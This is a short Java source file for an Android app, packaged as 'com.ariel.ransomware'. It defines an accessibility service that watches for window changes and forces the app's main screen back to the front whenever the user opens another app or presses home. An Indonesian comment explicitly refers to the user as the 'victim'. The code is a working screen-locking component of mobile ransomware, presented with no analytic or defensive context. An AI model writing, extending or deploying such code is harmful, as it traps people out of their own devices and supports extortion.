package com.ariel.ransomware;

import android.accessibilityservice.AccessibilityService;
import android.content.Intent;
import android.view.accessibility.AccessibilityEvent;

public class LockService extends AccessibilityService {
    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            CharSequence packageName = event.getPackageName();
            if (packageName != null && !packageName.equals("com.ariel.ransomware")) {
                // Kalau korban buka app lain atau nekan home, tarik balik ke depan
                Intent intent = new Intent(this, MainActivity.class);
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT);
                startActivity(intent);
            }
        }
    }

    @Override
    public void onInterrupt() {}
}
